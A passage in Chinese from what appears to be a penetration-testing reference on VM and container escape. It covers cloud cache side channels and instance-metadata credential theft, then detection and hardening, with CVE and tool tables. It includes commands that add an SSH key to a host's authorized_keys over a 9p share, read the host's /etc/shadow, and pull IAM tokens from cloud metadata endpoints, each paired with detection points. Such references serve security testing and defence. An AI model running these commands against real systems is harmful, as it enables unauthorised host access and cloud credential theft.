**前置条件**：已从容器逃到 guest（capability 滥用、`/proc` 写入、docker socket、cgroup release_agent、runc 类 CVE 任一），身份是 guest 内 root，需要第二个独立逃逸面。
**利用步骤**
```bash
cat /proc/cmdline | tr ' ' '\n' | grep -E 'console|root=|virt'
ls -l /dev/{vmci,vsock,vboxguest,vboxuser,kvm} /dev/virtio-ports/ 2>/dev/null
mount | grep -E '9p|virtiofs|vboxsf|vmhgfs'
systemctl list-units --type=service | grep -iE 'vmtoolsd|vboxadd|hv-|qemu-ga'
echo 'ssh-ed25519 AAAA... c' >> /mnt/9p/x/root/.ssh/authorized_keys    # 9p 挂宿主 /
cat /mnt/hgfs/<share>/hostroot/etc/shadow                              # hgfs 无隔离
```
**判据**：容器→guest 只算"逃一层"，判据是 `id` 为 guest root 且能读 guest 的 `/etc/shadow`；guest→host 必须有 §7–§21 任一真面（9p/hgfs 共享、QMP、管理面 CVE、Tools 注入、快照盘）。三面皆无时天花板 = guest root + 同宿主其他 VM 侧信道（§24）。
**检测点**：宿主 auditd 记录 qemu 对非 guest 路径的 `open`/`write`；`/var/lib/libvirt/images`、`/vmfs/volumes` 的写事件；guest 内新增 `9p`/`hgfs` 挂载。

---

## 七、云主机侧信道与元数据

### 24. 同租户攻击：缓存侧信道

**前置条件**：与目标同物理宿主；共享 LLC（多数共享型实例）；页去重开启（KSM）；SMT 同核且未打 MDS/L1TF 缓解。侧信道给的是**数据**，不是代码执行。
**利用步骤**
```bash
lscpu | grep -E 'Model name|Thread|Core|Socket|Hypervisor'
cat /sys/devices/system/cpu/vulnerabilities/{mds,l1tf,mmio_stale_data,gather_data_sampling}
grep -m1 -o 'rdcl_no\|ibrs_enhanced\|mds_no\|flush_l1d' /proc/cpuinfo
cat /sys/devices/system/cpu/smt/active; cat /sys/kernel/mm/ksm/{run,pages_shared,pages_sharing} 2>/dev/null
git clone https://github.com/IAIK/mastik && make -C mastik && mastik/bin/fr-l3 -i 1000 && mastik/bin/pp-l3
git clone https://github.com/cgvwzq/cache-query && ls cache-query     # 模板化 Prime+Probe
```
**判据**：Flush+Reload 延迟双峰（<100 / >200 cycle）→ 同 LLC 域且目标地址被同居者访问；`pages_sharing > 0` 且去重页可被自身触发变化 → 去重 oracle 成立；`vulnerabilities/mds` = `Vulnerable` + `smt/active` = 1 → RIDL/Fallout 类跨 VM 采样面开。
**检测点**：宿主 `perf stat -e cache-misses,LLC-load-misses` 的租户间相关性、`%st` 异常、`ksm` 使用量；对策只在平台侧（独占 pCPU、关 SMT、CAT/CLOS、关 KSM）。

### 25. 云厂商元数据与 IMDS 权限差异

**前置条件**：guest/容器能访问 `169.254.169.254`（AWS/Azure/GCP）、`100.100.100.200`（阿里云）、`metadata.tencentyun.com`（腾讯云）；实例挂了 role/托管身份。IMDS 凭据的实际价值高于"宿主机逃逸"：它直接是控制面权限。
**利用步骤**
```bash
# AWS：v1 直读，v2 需 PUT 取 token
curl -s -m2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ || {
  T=$(curl -sX PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token)
  curl -s -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/; }
# Azure：必须带 Metadata: true
curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
# GCP：必须带 Metadata-Flavor: Google
curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token
# 阿里云 / 腾讯云：纯 GET，无自定义头
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
```
**判据**：返回 `AccessKeyId`/`access_token`/`secret_access_key` → 拿到云控制面身份（后续按云 API 扩权，见 `cloud-container` 卡）；Azure/GCP 强制自定义头 → 不能加头的纯 SSRF 打不通，只能打允许改头的 SSRF 或已落地的 guest。
**检测点**：GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`；Azure Defender for Cloud 异常 token 请求；GCP audit `GenerateAccessToken`；CloudTrail 中来自非预期 IP 的 `AssumeRole`/`GetCallerIdentity`。

### 26. 云主机"宿主机逃逸"的现实门槛

**前置条件**：先判清自己在哪一层资源上——共享型实例、独占宿主、裸金属，三者的逃逸命题完全不同。
**利用步骤**
```bash
curl -s http://169.254.169.254/latest/meta-data/instance-type          # AWS，含 .metal 才是独占
curl -s -H Metadata:true 'http://169.254.169.254/metadata/instance/compute/vmSize?api-version=2021-02-01'
curl -s -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/instance/machine-type
lscpu | grep -E 'Socket|Core|Thread|NUMA node\(s\)'; cat /sys/devices/system/cpu/smt/active
lspci | grep -iE 'amazon|microsoft|google|virtio|nvme'
```
**判据**：实例族带 `.metal`/裸金属 → 你已在宿主，命题变成打 BMC/固件与相邻控制面；普通共享型 → 宿主机逃逸只有三条现实路径：管理面 CVE（§4/§8）、错误配置的直通与共享（§2/§19/§21）、硬件侧信道取数据（§24）。hypervisor 代码本身在云上不可直接打：版本不可见、无交互面。
**检测点**：guest 侧无；云侧靠 hypervisor 版本管理、VMSA 补丁节奏与宿主机基线。

---

## 八、防守视角

### 27. 检测 VM 逃逸的痕迹

**前置条件**：拿到宿主机/管理面（ESXi shell、vCenter、Hyper-V 宿主、libvirt 宿主、VBox 宿主）的只读权限。
**利用步骤**
```bash
# VMware ESXi
esxcli system syslog config get; esxcli network firewall ruleset list | grep -i slp
tail -f /var/log/vmkernel.log | grep -iE 'GuestRpc|VMXNET3|MonitorLoop|svga|9p|Heap'
grep -iE 'uploadova|vropspluginui|vsanhealth' /var/log/vmware/vpxd/vpxd.log
esxcli network ip connection list | grep -E ':427|:902|:443'
find /vmfs/volumes -maxdepth 4 \( -name '*.args' -o -name 'HOW_TO_RESTORE' \) 2>/dev/null
# Hyper-V 宿主
Get-WinEvent -ListLog *Hyper-V* | ft LogName,RecordCount
Get-WinEvent -LogName Microsoft-Windows-Hyper-V-VMMS-Admin -MaxEvents 50 | ft TimeCreated,Id,Message
Get-VM | Get-VMIntegrationService | ft VMName,Name,Enabled
# VirtualBox / QEMU
grep -iE 'HGCM|SharedFolders|Guest Log' "$HOME/.VirtualBox/VMs/<vm>/Logs/VBox.log"
grep -iE 'virtio-9p|monitor|seccomp|qemu: hardware error' /var/log/libvirt/qemu/<vm>.log
ausearch -m SECCOMP -ts recent; ausearch -f /dev/kvm -ts recent
```
**判据**：出现"guest 引发的宿主侧写"即确认逃逸——9p/hgfs 目录 mtime 变化、宿主 `authorized_keys`/`cron.d` 变动、`vmx`/`qemu` fork 出 shell、vCenter 未授权 API 返回 200。只有 guest 内异常而无宿主侧写，说明还在 guest 层。
**检测点（按信噪比排序）**：`vmx`/`qemu` 日志中 `GuestRpc`、`virtio-9p`、`monitor` 突发 > hypervisor bugcheck 事件 > 管理面 443 未授权上传 > guest 内 vmtoolsd/VBoxService 重启 > 共享目录新增 reparse point。

### 28. 加固点：关共享、升 Tools、限管理面

**前置条件**：有对应平台的配置权限。
**利用步骤**
```bash
# VMware .vmx / vSphere 高级设置（以下每条置 TRUE 或指定值）
# isolation.tools.copy.disable=TRUE        isolation.tools.paste.disable=TRUE
# isolation.tools.dnd.disable=TRUE         isolation.tools.hgfs.disable=TRUE
# isolation.tools.autoInstall.disable=TRUE isolation.device.connectable.disable=TRUE
# vmci0.unrestricted=FALSE                 tools.guestlib.enableHostInfo=FALSE
esxcli network firewall ruleset set --ruleset-id=slp --enabled=false
esxcli network firewall ruleset set --ruleset-id=sshServer --enabled=false
esxcli system settings advanced set -o /UserVars/ESXiShellTimeOut -i 600
vim-cmd vmsvc/getallvms | awk 'NR>1{print $1}' | while read id; do vim-cmd vmsvc/get.config $id | grep -iE 'isolation|vmci'; done
# Hyper-V
Disable-VMIntegrationService -VMName <vm> -Name 'Guest Service Interface'
Set-VM -VMName <vm> -EnhancedSessionTransportType HvSocket -EnhancedSessionModePolicy Off
Set-VMSwitch -Name <vswitch> -EnableDhcpGuard $true -EnableRouterGuard $true
Get-VM | Set-VMProcessor -ExposeVirtualizationExtensions $false
# VirtualBox
VBoxManage modifyvm <vm> --clipboard-mode disabled --draganddrop disabled
VBoxManage sharedfolder remove <vm> --name <share>
# QEMU / libvirt
qemu-system-x86_64 -M q35 -nodefaults -no-fd-bootchk -runas qemu -monitor none \
  -sandbox on,obsolete=deny,elevateprivileges=deny,spawn=deny,resourcecontrol=deny \
  -qmp unix:/run/qmp.sock,server=on,wait=off \
  -virtfs local,path=/srv/share,mount_tag=s,security_model=mapped-xattr,readonly=on
```
**判据**：加固后 guest 内 `vmware-hgfsclient` 返回空、`VBoxControl sharedfolder list` 为空、`mount -t 9p` 失败，且 `ps -o args= -C qemu-system-x86_64` 带 `-sandbox on`、`-runas qemu`；`esxcli network firewall ruleset list | grep slp` 显示 `slp false`；`Get-VMIntegrationService` 中 Guest Service Interface 为 False。
**检测点**：配置漂移（vSphere Host Profile、DSC、Ansible 基线）；`.vmx` 中上述键逐条存在性；Tools/Integration Services/Guest Additions 版本基线统一到当前补丁号。

---

## 九、判据与工具表

| 平台 | 判断命令 | 已知 CVE | 利用门槛 |
|---|---|---|---|
| VMware ESXi / vCenter | `dmidecode -s system-product-name`；`cpuid -1 -r \| grep -A1 0x40000000` → `VMwareVMware`；`systemd-detect-virt -v` → vmware | 21972、21985、21974、34048、37085、38812、22224/22225/22226（均 CVE-2021/2023/2024/2025 编号）、CVE-2022-31676 | 管理面 CVE 中；hgfs 共享低；guest→host 内存破坏高 |
| VMware Workstation/Fusion | `vmware-mount.exe /?`；`vmware-vdiskmanager -R disk.vmdk` | 同族修复件的宿主侧设备模型 CVE | 低（本机文件系统即可挂 vmdk） |
| Hyper-V | `cpuid ...` → `Microsoft Hv`；`systeminfo \| findstr /i Hyper-V`；`ls /sys/bus/vmbus/devices/` | CVE-2021-28476（vmswitch）、CVE-2024-21407、CVE-2024-38080 | vmswitch 逃逸高；`vmcompute` 提权低–中 |
| VirtualBox | `cpuid ...` → `VBoxVBoxVBox`；`VBoxControl --version`；`ls -l /dev/vboxguest /dev/vboxuser` | CVE-2020-2902/2903/2904/2905、CVE-2023-21987/21991 | 共享文件夹逃逸低；HGCM 内存破坏高 |
| KVM / QEMU | `lspci -nnk \| grep -i virtio`；`virt-what` → kvm；`qemu-system-x86_64 --version` | CVE-2015-3456（VENOM）、CVE-2019-14378（SLiRP）、CVE-2016-7116 / CVE-2021-20181 / CVE-2023-2861（9pfs） | 9p/virtfs 逃逸低；设备模型内存破坏高 |
| Xen | `cat /sys/hypervisor/type` → xen；`xl info`；`dmesg \| grep -i xen` | CVE-2015-7835（XSA-148）、CVE-2017-5753/5715/5754 系列 | 高 |
| 公有云主机（共享型） | `curl -s -H Metadata:true http://169.254.169.254/metadata/instance?...`；`cat /sys/devices/system/cpu/vulnerabilities/*` | CVE-2018-3646、CVE-2018-12126/12127/12130/12131/12207、CVE-2022-40982、CVE-2023-20593、CVE-2020-0543 | 数据侧信道中–高；宿主机代码执行无公开路径 |
| 容器（前置层） | `systemd-detect-virt --container`；`ls /.dockerenv`；`cat /proc/1/cgroup` | 与虚拟化无关，见 `cloud-container` 卡 | 低–中（取决于 capability） |

| 工具 / 命令 | 用途 | 备注 |
|---|---|---|
| `systemd-detect-virt -v` / `--container` | 一键判平台（VM 与容器两维度） | 内建，最省事 |
| `virt-what` | 输出多层虚拟化（如 `kvm` + `docker`） | 需安装 |
| `cpuid -1 -r` | 读 CPUID 0x40000000 的 hypervisor 厂商串 | `VMwareVMware`/`Microsoft Hv`/`KVMKVMKVM`/`VBoxVBoxVBox`/`XenVMMXenVMM`/`TCGTCGTCG` |
| `dmidecode -s system-product-name` | SMBIOS 层平台指纹 | 需 root |
| `vmware-hgfsclient` / `vmware-toolbox-cmd` / `vmware-rpctool` | HGFS 枚举、Tools 状态、VMX RPC 读写 | open-vm-tools 自带 |
| `VBoxControl guestproperty` / `VBoxManage guestproperty` | guestproperty 两端读写 | Guest Additions / 宿主 |
| `qemu-nbd` + `guestmount` | 把 vmdk/qcow2 当文件挂载 | 离线改盘主力 |
| `vmware-mount.exe` / `vmware-vdiskmanager` | Windows 挂 vmdk / 修复扩容 | Workstation 安装目录 |
| `virt-customize` | 离线注 key、跑命令、改计划任务 | libguestfs |
| `vmss2core` + `vol`（Volatility 3） | 快照内存 → core → 取凭据 | `vol -f x.core windows.hashdump.Hashdump` |
| `mastik`（fr-l3 / pp-l3 / ff-l3） | LLC 侧信道 | IAIK，`make` 出 `bin/` |
| `cache-query` | 模板化 Prime+Probe | 跨 VM 缓存探测 |
| `ncat --vsock 2 <port>` | 宿主 vsock 可达性 | 绕网络策略的宿主直连判定 |
| `ausearch -m SECCOMP` / `-f /dev/kvm` | 宿主机审计命中 | libvirt 防护生效性验证 |
| `Get-WinEvent -ListLog *Hyper-V*` | Hyper-V 全通道枚举 | 逃逸痕迹的起点 |
